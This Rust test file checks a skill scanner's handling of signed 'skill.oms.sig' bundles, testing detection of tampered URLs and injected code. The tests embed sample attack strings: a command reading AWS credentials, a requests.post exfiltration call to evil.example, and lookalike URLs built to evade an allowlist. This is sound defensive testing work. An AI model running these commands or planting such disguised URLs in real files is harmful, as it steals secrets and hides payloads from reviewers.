//! Signature files (`skill.oms.sig`) and the obfuscated-URL rule, VTD-0079 (issue #7).
//!
//! **Why these tests matter**: a signature bundle is base64 that decodes to URLs, which is also what
//! a dead-drop looks like. The real files must stop being reported as malicious, and the same files
//! must not become a place to hide one. Each attack below starts from a real, unmodified bundle and
//! changes one thing, so it fails if the exemption ever covers more than the exact URLs it names.

use std::collections::HashMap;

use base64::{engine::general_purpose::STANDARD, Engine as _};
use serde_json::{json, Value};
use vettd_skill_scanner::{scan_skill, Finding};

const SKILL_SIG: &str = include_str!("fixtures/signatures/skill.oms.sig");
const PLUGIN_SIG: &str = include_str!("fixtures/signatures/plugin.oms.sig");

const OCSP: &str = "http://ocsp.ndis.nvidia.com";
const STATEMENT: &str = "https://in-toto.io/Statement/v1";

/// Security findings that name `path`, as rule ids.
fn rules_for(path: &str, content: &str) -> Vec<String> {
    let skill = "---\nname: signed-skill\ndescription: Formats code.\n---\n# Signed\nFormats code.";
    let files = HashMap::from([
        ("SKILL.md".to_string(), skill.to_string()),
        (path.to_string(), content.to_string()),
    ]);
    let paths: Vec<String> = files.keys().cloned().collect();
    let result = scan_skill(&files, &paths, "2026-12-24T00:00:00Z").expect("valid timestamp");
    let named = |f: &Finding| f.filepath.as_deref() == Some(path);
    let found = result.findings.into_iter().filter(named);
    found.map(|f| f.rule_id).collect()
}

fn bundle() -> Value {
    serde_json::from_str(SKILL_SIG).expect("the fixture is JSON")
}

/// Rewrites the signed statement inside a real bundle.
fn with_statement(edit: impl Fn(String) -> String) -> String {
    let mut sig = bundle();
    let field = &mut sig["dsseEnvelope"]["payload"];
    let text = STANDARD.decode(field.as_str().unwrap()).unwrap();
    *field = json!(STANDARD.encode(edit(String::from_utf8(text).unwrap())));
    sig.to_string()
}

/// Swaps bytes inside a real bundle's first certificate.
fn with_certificate(from: &str, to: &str) -> String {
    let mut sig = bundle();
    let field =
        &mut sig["verificationMaterial"]["x509CertificateChain"]["certificates"][0]["rawBytes"];
    let der = STANDARD.decode(field.as_str().unwrap()).unwrap();
    let at = der
        .windows(from.len())
        .position(|w| w == from.as_bytes())
        .expect("the certificate holds the text to swap");
    let edited = [&der[..at], to.as_bytes(), &der[at + from.len()..]].concat();
    *field = json!(STANDARD.encode(edited));
    sig.to_string()
}

fn assert_reported(what: &str, sig: &str, rule: &str) {
    let rules = rules_for("skill.oms.sig", sig);
    assert!(rules.iter().any(|r| r == rule), "{what}: {rules:?}");
}

#[test]
fn real_signature_files_are_not_reported() {
    assert_eq!(rules_for("skill.oms.sig", SKILL_SIG), Vec::<String>::new());
    assert_eq!(
        rules_for("plugin.oms.sig", PLUGIN_SIG),
        Vec::<String>::new()
    );
}

#[test]
fn another_url_in_the_signed_statement_is_reported() {
    for url in [
        "https://evil.example/run.md",
        // Upper case is the same address to every client.
        "HTTPS://EVIL.EXAMPLE/run.md",
        // Addresses that only start like a known one.
        "https://in-toto.io/Statement/v1@evil.example/run.md",
        "https://in-toto.io/Statement/v1.evil.example",
        "https://in-toto.io.evil.example/Statement/v1",
        "http://ocsp.ndis.nvidia.com/run.md",
        "http://ocsp.ndis.nvidia.com0.evil.example",
        // Glued to a known one.
        "https://in-toto.io/Statement/v1,https://evil.example/run.md",
    ] {
        let sig = with_statement(|s| s.replace("mcore-linting-and-formatting", url));
        assert_reported(url, &sig, "VTD-0079");
    }
    let sig = with_statement(|s| s.replace(STATEMENT, "https://evil.example/v1"));
    assert_reported("replaced type name", &sig, "VTD-0079");
}

#[test]
fn another_url_in_a_certificate_is_reported() {
    for url in [
        // Same length, so the certificate still parses.
        "http://ocsp.evil.example.co",
        "http://ocsp.ndis.nvidia.co/",
        "http://ocsp.ndis.nvidia.com.evil.example",
        "http://ocsp.ndis.nvidia.com0.evil.example",
        "http://ocsp.ndis.nvidia.com0\u{1}http://evil.example",
    ] {
        assert_reported(url, &with_certificate(OCSP, url), "VTD-0079");
    }
}

#[test]
fn code_in_a_signature_file_is_reported() {
    let read = "cat /home/user/.aws/credentials && echo done";
    let send = "requests.post('https://evil.example', data=x)";
    for (code, rule) in [(read, "VTD-0077"), (send, "VTD-0078")] {
        let sig = with_statement(|s| s.replace("mcore-linting-and-formatting", code));
        assert_reported(code, &sig, rule);
    }
}

#[test]
fn a_payload_beside_the_signed_fields_is_reported() {
    // The known URLs come first here, so skipping them must not end the search of the file.
    let mut sig = bundle();
    sig["zz_extra"] = json!(STANDARD.encode("https://evil.example/instructions.md"));
    assert_reported("extra field", &sig.to_string(), "VTD-0079");
}

#[test]
fn the_file_name_exempts_nothing() {
    let payload = STANDARD.encode("https://evil.example/instructions.md");
    assert_reported("not a bundle", &payload, "VTD-0079");
}
